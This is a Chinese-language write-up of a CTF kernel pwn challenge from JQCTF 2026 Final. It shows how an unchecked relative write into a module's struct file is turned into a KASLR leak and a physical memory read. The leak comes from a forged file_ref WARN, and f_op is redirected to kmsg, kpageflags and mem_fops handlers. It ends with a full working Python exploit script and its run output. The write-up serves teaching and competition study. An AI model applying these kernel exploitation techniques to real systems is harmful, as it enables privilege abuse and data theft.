# 0x00. 一切开始之前

本题是 JQCTF 2026 Final 的一道 Kernel Pwn，题目只提供了 `bzImage`、`rootfs.cpio` 与启动脚本。内核版本为 `6.18.38`，开启了 KASLR、SMEP、SMAP、Hardened Usercopy 与 KCFI 等常规保护；QEMU 只有一个 vCPU，内存大小为 512 MiB。

题目给出的参考是 D3CTF 2023 的 `d3kcache`。那道题的核心思想是：

- 将一个很弱的内存破坏转化为页级 UAF；
- 使用 `pipe_buffer` 建立对物理内存的读写；
- 在不知道或不依赖传统内核 ROP 的情况下完成利用。

本题同样适合从“页”而不是“对象”的角度考虑。不过仔细分析模块后可以发现，这次并不需要复刻完整的 cross-cache 与自写管道：题目直接提供了修改 `struct file` 的能力，只要将 `f_op` 重定向到内核中已有且 KCFI 类型兼容的操作表，就能把漏洞依次转化成：

```text
struct file 相对任意写
        ↓
触发 file_ref WARN
        ↓
伪造 kmsg file_operations，泄漏 KASLR
        ↓
伪造 kpageflags file_operations，筛选物理页
        ↓
重定向到 mem_fops，读取物理内存
        ↓
直接从 page cache 中取出 flag
```

相较于传统的 `commit_creds(init_cred)`，直接读取 Flag 的好处是完全不需要执行内核 ROP，也不需要绕过 `echod` 的 seccomp。



# 0x01. 题目分析

## 1.1 启动流程

解包 `rootfs.cpio` 后可以看到 `/init` 的关键逻辑：

```sh
[ -b /dev/vda ] && flag=$(dd if=/dev/vda bs=256 count=1 2>/dev/null \
    | tr -d '\000' | head -n 1)
[ -n "$flag" ] || flag="flag{local_test_placeholder}"

printf '%s' "$flag" > /root/flag
chmod 400 /root/flag
chmod 700 /root

insmod /opt/echo.ko
/opt/echod &
```

Flag 被写进 initramfs 根文件系统中的 `/root/flag`。因此即使无法让 `echod` 调用 `open()`，只要能读取物理内存，仍然可以从该文件的 page-cache 页面中找回内容。

`echod` 是一个静态链接、无 PIE 的服务程序。它先将 UID/GID 全部降为 `65534`，随后设置 `no_new_privs` 与 seccomp，只允许：

```text
read
write
close
accept
setsockopt
```

主循环在 TCP 31337 端口接收固定的 `0x420` 字节，再原样写回：

```c
for (;;) {
    client = accept(server, NULL, NULL);

    while (read_full(client, echo_buf, 0x420) == 0x420)
        write_full(client, echo_buf, 0x420);

    close(client);
}
```

由于程序是 non-PIE，模块需要使用的用户缓冲区可以固定为：

```text
echo_buf = 0x4b4b20
```


## 1.2 网络协议

`echo.ko` 注册了一个 `NF_INET_LOCAL_OUT` Netfilter Hook。也就是说，请求首先由 `echod` 正常读入；当 `echod` 将数据写回客户端时，模块才在当前进程上下文中解析并修改响应。

请求结构如下：

```c
struct echo_request {
    uint32_t magic;       /* 0x4543484f */
    uint32_t cmd;
    uint64_t a;
    uint64_t b;
    uint64_t c;
    uint8_t  data[0x400];
};                       /* sizeof = 0x420 */
```

响应同样为 `0x420` 字节：

```text
+0x00  uint32_t magic
+0x04  int64_t  retval
+0x0c  uint8_t  data[]
```

模块支持的命令可以概括为：

| 命令 | 功能 |
| --- | --- |
| `0` | 返回成功 |
| `1` | 创建 shmem file，安装到 `echod` 的 fdtable，并在模块中保存额外引用 |
| `2` | 相对 `g_obj` 写入一个 qword |
| `3` | 调用 `g_obj->f_op->read()` |
| `4` | 先将数据复制到用户地址，再调用 `g_obj->f_op->write()` |
| `5` | 校验 `f_op` 后调用 `read_iter()` |
| `6` | 校验 `f_op` 后调用 `write_iter()` |
| `7` | 关闭命令 1 创建的 fd |

命令 1 的核心逻辑可以还原为：

```c
file = shmem_file_setup("echo", 0, 0);
fd = get_unused_fd_flags(O_CLOEXEC);

get_file(file);                 /* 模块额外持有一个引用 */
g_obj = file;
g_obj_orig_fops = file->f_op;
g_obj_fd = fd;

fd_install(fd, file);           /* fdtable 中持有另一个引用 */
```

新建文件在本内核中的关键字段为：

```text
struct file +0x08  f_op
struct file +0x10  f_mapping
struct file +0x18  private_data
struct file +0x20  f_inode
struct file +0xb0  f_ref
```

正常情况下，模块引用与 fdtable 引用使 `f_ref` 的 raw value 为 `1`。


## 1.3 漏洞点

命令 2 没有检查偏移：

```c
case CMD_WRITE64:
    mutex_lock(&g_lock);

    if (!g_obj) {
        ret = -ENXIO;
        break;
    }

    *(uint64_t *)((char *)g_obj + req->a) = req->b;
    ret = 0;

    mutex_unlock(&g_lock);
    break;
```

因此攻击者可以相对 `struct file` 进行任意 qword 写。虽然不知道 `g_obj` 的堆地址，但 `struct file` 内各字段的偏移是固定的，已经足以修改 `f_op` 与 `f_ref`。

命令 3 则提供了间接调用原语：

```c
case CMD_READ:
    pos = req->a;
    count = req->b;
    user_buf = (void __user *)req->c;

    read_fn = g_obj->f_op->read;
    if (!read_fn)
        return -ENXIO;

    ret = read_fn(g_obj, user_buf, count, &pos);
    if (ret > 0)
        copy_from_user(resp->data, user_buf, ret);
```

间接调用受 KCFI 保护，不能简单将 `read` 改成任意 gadget。不过只要目标本身就是签名如下的合法 read handler，KCFI 检查便会自然通过：

```c
ssize_t (*read)(struct file *, char __user *, size_t, loff_t *);
```

这正是本题的突破口。



# 0x02. 漏洞利用

## Step.I - 篡改 file_ref，制造可恢复 WARN

首先执行命令 1，创建一个正常的 shmem file。

Linux 6.18 已经使用新的 `file_ref` 编码。将 `file + 0xb0` 改成：

```c
FILE_REF_NOREF = 0xffffffffffffffff;
```

随后再次执行命令 1。畸形引用计数会在旧文件的 `fput()` 中进入：

```text
fput()
  └── __file_ref_put()
        └── __file_ref_put_badval()
```

这里触发的是 WARN 而非不可恢复的 BUG，因此内核打印寄存器、调用栈和 `Code:` 后仍会继续执行。命令 1 随后创建一个新的、字段正常的 shmem file，服务不会退出。

其日志形如：

```text
WARNING: CPU: 0 PID: 74 at fs/file.c:36
    __file_ref_put_badval+0x63/0x70

RIP: 0010:__file_ref_put_badval+0x63/0x70
Code: ... 49 89 fe 48 c7 c7 46 9e 94 9d e8 ... <0f> 0b ...

Call Trace:
 __file_ref_put+0x2b/0x50
 fput+0x37/0x70
 echo_dispatch+0x2e9/0x6f0 [echo]
```

现在的问题变成：如何在不知道 KASLR 的情况下读到 `/proc/kmsg`？


## Step.II - 两字节覆写 f_op，读取 /proc/kmsg

本内核中相关操作表的链接地址为：

```text
shmem_file_operations   0xffffffff824202c0
kmsg_proc_ops           0xffffffff8242f150
```

Linux 中 `struct file_operations` 与 `struct proc_ops` 的函数指针布局不同：

```text
file_operations::read   +0x18
proc_ops::proc_read     +0x10
```

因此，如果让 `f_op` 指向 `kmsg_proc_ops - 8`：

```text
fake_kmsg_fops = 0xffffffff8242f148
```

那么模块在读取 `f_op->read` 时，实际取到的正好是：

```c
kmsg_proc_ops.proc_read == kmsg_read;
```

`kmsg_read()` 的函数签名与传统 `.read` 相同，所以 KCFI 检查能够通过。

更重要的是，`shmem_file_operations` 与 `fake_kmsg_fops` 位于同一个 64 KiB 窗口内。KASLR 对两者增加相同的 slide，因此只需要修改指针最低两字节，无需提前知道 slide。

命令 2 固定写入 8 字节。为了仅覆盖 `f_op` 的低两字节，可以从 `struct file + 2` 开始写：

```text
                 struct file
                 +0              +8
                 ┌───────────────┬────────────────────────┐
write64(+2) ---> │ 00 00 00 00 00 00 │ 48 f1 │ .... .... │
                 └───────────────┴────────────────────────┘
                                      f_op low 16 bits
```

对应 payload：

```python
low16 = 0xf148
write64(2, low16 << 48)
```

前六个零只会破坏 `struct file` 开头当前利用路径不依赖的锁/模式字段，而 `f_op` 的高六字节保持不变。

此后命令 3 就等价于读取 `/proc/kmsg`：

```python
chunk = cmd_read(position=0, size=0x400, user_buf=0x4b4b40)
```


## Step.III - 从 WARN 机器码恢复完整 KASLR

符号文件中，`__file_ref_put_badval()` 的警告路径包含：

```asm
mov $0xffffffff82949e46, %rdi
call __warn_printk
```

这是一个带重定位的 `mov imm32, rdi`。启动时 KASLR 会修正机器码中的四字节立即数，而 WARN 的 `Code:` 行会把修正后的字节打印出来。

远程环境中读到：

```text
48 c7 c7 46 9e 94 9d e8
```

按小端序解析立即数：

```python
runtime_imm = 0x9d949e46
link_imm    = 0x82949e46

kaslr_slide = runtime_imm - link_imm
             = 0x1b000000
```

这样便获得了完整的 KASLR slide，而不是仅仅猜测 `f_op` 的低三字节。

EXP 中使用正则从 WARN 之后寻找：

```python
rb"48 c7 c7 ([0-9a-f]{2}) ([0-9a-f]{2}) "
rb"([0-9a-f]{2}) ([0-9a-f]{2}) e8"
```

并额外检查结果必须小于 `0x40000000` 且按 2 MiB 对齐，以避免误识别启动日志中的其他机器码。


## Step.IV - 伪造 kpageflags 操作表，筛选 page cache

有了 KASLR 后，可以直接覆写完整的 `f_op` 指针。

`kpageflags_proc_ops` 的链接地址为：

```text
kpageflags_proc_ops      0xffffffff8242f200
```

同样利用 `proc_ops` 与 `file_operations` 的 8 字节布局差，构造：

```text
fake_kpageflags_fops     0xffffffff8242f1f8
```

最终写入：

```python
f_op = fake_kpageflags_fops + kaslr_slide
```

此时命令 3 调用的是 `kpageflags_read()`。每个 PFN 对应一个 8 字节 flags 值，512 MiB 内存共有：

```text
512 MiB / 4 KiB = 131072 pages
```

一次最多读取 `0x400` 字节，即 128 个 PFN。读取整个 `/proc/kpageflags` 只需要：

```text
131072 / 128 = 1024 requests
```

Flag 是由 `/init` 写入 ramfs 文件的，其数据页会表现为 up-to-date 的 page-cache 页面。为了排除绝大多数无关页，保留：

```c
flags & KPF_UPTODATE
```

同时排除：

```c
KPF_SLAB
KPF_BUDDY
KPF_ANON
KPF_PGTABLE
```

在本地和远程环境中，131072 个物理页最终都只剩下 573 个候选页。


## Step.V - 重定向到 mem_fops，读取物理内存

内核中 `/dev/mem` 的操作表为：

```text
mem_fops = 0xffffffff8249f0d0
```

其关键字段：

```c
mem_fops.read  = read_mem;
mem_fops.write = write_mem;
```

将 `f_op` 改为：

```python
MEM_FOPS + kaslr_slide
```

命令 3 就变为物理内存读取：

```c
read_mem(g_obj, user_buf, count, &physical_address);
```

`count` 被模块限制为 `0x400`，但已经足够读取每个候选页的开头。遍历上一步得到的 PFN：

```python
for pfn in candidates:
    data = physical_read(pfn << 12, 0x400)
    if re.search(rb"flag\{[^}\x00\r\n]+\}", data):
        print(flag)
        break
```

由于 `/root/flag` 只有几十字节，并且位于文件第一页的起始位置，很快便能命中，无需扫描完整的 512 MiB 物理空间。

这里虽然 `mem_fops.write` 也能被命令 4 调用，但 Hardened Usercopy 会阻止直接覆盖 linear kernel text。本题只需要物理读，因此没有必要继续构造 USMA 或内核页表覆写。



# 0x03. Final Exploitation

完整 EXP 位于同目录下的 `solve.py`。脚本保持一条 TCP 长连接，避免 1024 次 `kpageflags` 查询受到重复握手开销影响。

```python
#!/usr/bin/env python3
import argparse
import re
import socket
import struct
import sys
import time


MAGIC = 0x4543484F
PACKET_SIZE = 0x420
DATA_SIZE = 0x400
USER_BUFFER = 0x4B4B40

CMD_NEW = 1
CMD_WRITE64 = 2
CMD_READ = 3

FILE_FOP = 0x08
FILE_REF = 0xB0

KMSG_FAKE_FOPS = 0xFFFFFFFF8242F148
KPAGEFLAGS_FAKE_FOPS = 0xFFFFFFFF8242F1F8
MEM_FOPS = 0xFFFFFFFF8249F0D0
FILE_REF_WARN_STRING = 0xFFFFFFFF82949E46

KPF_UPTODATE = 1 << 3
KPF_SLAB = 1 << 7
KPF_BUDDY = 1 << 10
KPF_ANON = 1 << 12
KPF_PGTABLE = 1 << 26


class Echo:
    def __init__(self, host, port, timeout):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.sock.settimeout(timeout)

    def close(self):
        self.sock.close()

    def recvn(self, size):
        data = bytearray()
        while len(data) < size:
            chunk = self.sock.recv(size - len(data))
            if not chunk:
                raise EOFError("service closed the connection")
            data += chunk
        return bytes(data)

    def request(self, cmd, a=0, b=0, c=0, data=b""):
        packet = struct.pack(
            "<IIQQQ",
            MAGIC,
            cmd,
            a & 0xffffffffffffffff,
            b & 0xffffffffffffffff,
            c & 0xffffffffffffffff,
        )
        packet += data.ljust(DATA_SIZE, b"\0")
        self.sock.sendall(packet)

        response = self.recvn(PACKET_SIZE)
        if struct.unpack_from("<I", response)[0] != MAGIC:
            raise RuntimeError("bad response magic")

        result = struct.unpack_from("<q", response, 4)[0]
        return result, response[12:12 + DATA_SIZE]

    def write64(self, offset, value):
        result, _ = self.request(CMD_WRITE64, offset, value)
        if result != 0:
            raise RuntimeError(f"WRITE64 returned {result}")

    def set_fops(self, address):
        self.write64(FILE_FOP, address)

    def read(self, position, size):
        result, data = self.request(
            CMD_READ, position, size, USER_BUFFER
        )
        if result < 0:
            raise RuntimeError(f"forged read returned {result}")
        return data[:result]


def parse_slide(log):
    warning = log.find(b"WARNING: CPU:")
    if warning < 0:
        return None

    match = re.search(
        rb"48 c7 c7 ([0-9a-f]{2}) ([0-9a-f]{2}) "
        rb"([0-9a-f]{2}) ([0-9a-f]{2}) e8",
        log[warning:],
    )
    if not match:
        return None

    immediate = int.from_bytes(
        bytes(int(group, 16) for group in match.groups()), "little"
    )
    slide = (
        immediate - (FILE_REF_WARN_STRING & 0xffffffff)
    ) & 0xffffffff

    if slide >= 0x40000000 or slide % 0x200000:
        raise RuntimeError(f"invalid KASLR slide {slide:#x}")
    return slide


def leak_kaslr(io):
    result, _ = io.request(CMD_NEW)
    if result < 0:
        raise RuntimeError(f"CMD_NEW returned {result}")

    io.write64(FILE_REF, 0xffffffffffffffff)

    result, _ = io.request(CMD_NEW)
    if result < 0:
        raise RuntimeError(f"second CMD_NEW returned {result}")

    io.write64(2, (KMSG_FAKE_FOPS & 0xffff) << 48)

    log = bytearray()
    for _ in range(128):
        log += io.read(0, DATA_SIZE)
        slide = parse_slide(log)
        if slide is not None:
            return slide

    raise RuntimeError("file_ref WARN not found")


def page_cache_candidates(io, slide, ram_mb):
    io.set_fops(KPAGEFLAGS_FAKE_FOPS + slide)

    page_count = ram_mb * 1024 * 1024 // 0x1000
    flags = []

    for first_pfn in range(0, page_count, DATA_SIZE // 8):
        count = min(DATA_SIZE // 8, page_count - first_pfn)
        raw = io.read(first_pfn * 8, count * 8)
        flags.extend(struct.unpack(f"<{count}Q", raw))

    excluded = KPF_SLAB | KPF_BUDDY | KPF_ANON | KPF_PGTABLE
    return [
        pfn for pfn, value in enumerate(flags)
        if value & KPF_UPTODATE and not value & excluded
    ]


def find_flag(io, slide, candidates):
    io.set_fops(MEM_FOPS + slide)
    pattern = re.compile(rb"flag\{[^}\x00\r\n]{1,256}\}")

    for pfn in candidates:
        data = io.read(pfn << 12, DATA_SIZE)
        match = pattern.search(data)
        if match:
            return match.group().decode(), pfn << 12
    return None, None


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("host", nargs="?", default="127.0.0.1")
    parser.add_argument("port", nargs="?", type=int, default=31337)
    parser.add_argument("--ram-mb", type=int, default=512)
    parser.add_argument("--timeout", type=float, default=10.0)
    args = parser.parse_args()

    started = time.monotonic()
    io = Echo(args.host, args.port, args.timeout)

    try:
        slide = leak_kaslr(io)
        print(f"[+] KASLR slide: {slide:#x}", file=sys.stderr)

        candidates = page_cache_candidates(io, slide, args.ram_mb)
        print(
            f"[+] page-cache candidates: {len(candidates)}",
            file=sys.stderr,
        )

        flag, physical = find_flag(io, slide, candidates)
        if flag is None:
            raise RuntimeError("flag was not found")

        print(
            f"[+] flag physical address: {physical:#x}",
            file=sys.stderr,
        )
        print(
            f"[+] completed in {time.monotonic() - started:.2f}s",
            file=sys.stderr,
        )
        print(flag)
    finally:
        io.close()


if __name__ == "__main__":
    main()
```

本地运行：

```sh
./solve.py 127.0.0.1 31337
```

两次独立启动分别得到不同的 KASLR slide 与物理页地址：

```text
[+] KASLR slide: 0x11a00000
[+] page-cache candidates: 573
[+] flag physical address: 0x18bbd000
[+] completed in 7.35s
flag{wdnioiacmnioniownic}

[+] KASLR slide: 0x25a00000
[+] page-cache candidates: 573
[+] flag physical address: 0x077e5000
[+] completed in 7.76s
flag{wdnioiacmnioniownic}
```

远程运行：

```sh
./solve.py 60.205.163.215 18043
```

实际输出：

```text
[+] KASLR slide: 0x1b000000
[+] page-cache candidates: 573
[+] flag physical address: 0x1dfbf000
[+] completed in 54.60s
flag{ech0_3cho_7591bed2-019b-4699-9b06-5484547ee5b4_XImrO}
```



# 0x04. 总结

这道题的关键并不是单纯地“有一个任意写”，而是如何在 KASLR、KCFI、SMEP/SMAP 与 seccomp 同时存在的情况下，将这个写原语稳定地升级：

1. `file_ref` 的异常状态提供了一个不会立即终止服务的 WARN；
2. 同一 64 KiB 窗口内的 `proc_ops` 让两字节 partial overwrite 足以获得 `/proc/kmsg`；
3. WARN 打印的重定位机器码泄漏了精确 KASLR slide；
4. `kpageflags_read` 将 512 MiB 的盲扫缩小到 573 个候选页；
5. `read_mem` 最终提供物理内存读取，直接完成 Flag 提取。

参考 D3CTF 2023 `d3kcache` 的页级利用思路，本题同样把最终目标落在物理页上；区别在于，这里借助合法且类型兼容的 `file_operations` 完成了原语升级，因此无需继续构造 pipe-buffer 页级 UAF 与三级自写管道。

参考资料：

- [D3CTF 2023 d3kcache 官方题解](./d3ctf2023-d3cache-official.md)
- [arttnba3：D3CTF 2023 d3kcache](https://arttnba3.cn/2023/05/02/CTF-0X08_D3CTF2023_D3KCACHE/)
